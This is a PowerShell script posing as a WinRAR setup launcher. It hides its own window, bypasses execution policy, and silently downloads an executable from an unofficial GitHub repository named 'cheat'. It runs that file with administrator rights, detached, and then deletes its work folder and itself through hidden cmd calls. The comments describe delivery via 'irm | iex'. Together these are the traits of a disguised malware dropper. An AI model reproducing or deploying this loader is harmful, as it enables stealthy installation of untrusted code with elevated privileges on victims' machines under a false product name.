<#
    WinRar_setup -- hidden + detached launcher
    - ASCII-only (PS 5.1 safe, no BOM needed)
    - PS window: hidden (via self re-launch)
    - Download progress: hidden
    - exe: launched elevated, no -Wait -> full detachment
    - Cleanup + self-delete: async via cmd, don't block PS
    - UAC prompt: VISIBLE (cannot be hidden by design)
#>

$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'   # hide progress bars

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'

# --- Self re-launch hidden (only when launched from a file) ---
# When launched via `irm | iex`, there is no file -> PS window is whatever
# the user already has open, cannot be hidden retroactively.
$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

if ($Self -and ($args -notcontains '-silent')) {
    $childArgs = @(
        '-NoProfile','-ExecutionPolicy','Bypass',
        '-WindowStyle','Hidden',
        '-File', "`"$Self`"",
        '-silent'
    )
    Start-Process -FilePath 'powershell.exe' -ArgumentList $childArgs -WindowStyle Hidden
    exit 0    # original visible console closes immediately
}

# --- TLS ---
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    # --- Silent download with 2 attempts ---
    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing -ErrorAction Stop
            if ((Test-Path -LiteralPath $OUT) -and
                ((Get-Item -LiteralPath $OUT).Length -ge 10MB)) {
                $ok = $true
                break
            }
        } catch { }
    }
    if (-not $ok) { exit 1 }

    # --- Launch elevated, DETACHED, hidden window ---
    # No -Wait  : PowerShell does not block -> PS can exit immediately.
    # -Verb RunAs: child is created by AppInfo/consent, NOT by PS
    #              -> survives PS exit / console close / irm|iex session end.
    # -WindowStyle Hidden: hides console window; GUI windows of the exe
    #              (WinRAR installer is GUI) still appear - cannot hide those.
    try {
        Start-Process -FilePath $OUT -Verb RunAs -WindowStyle Hidden | Out-Null
    } catch {
        # Most common: UAC prompt declined by user
        exit 1
    }

    # Brief pause so exe initializes before we exit
    Start-Sleep -Seconds 2

    # --- Async cleanup: delete WORK_DIR after 2 minutes ---
    # Runs in detached cmd; if exe is still using files, rmdir fails silently
    # and files remain in TEMP (cleaned later by Disk Cleanup).
    $cleanup = "ping 127.0.0.1 -n 120 >nul & rmdir /s /q `"$WORK_DIR`" >nul 2>&1"
    Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden `
                  -ArgumentList @('/c', $cleanup) | Out-Null

} catch {
} finally {
    # --- Self-delete (only when launched from a file) ---
    if ($Self) {
        $sd = "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`" >nul 2>&1"
        Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden `
                      -ArgumentList @('/c', $sd) | Out-Null
    }
}

exit 0
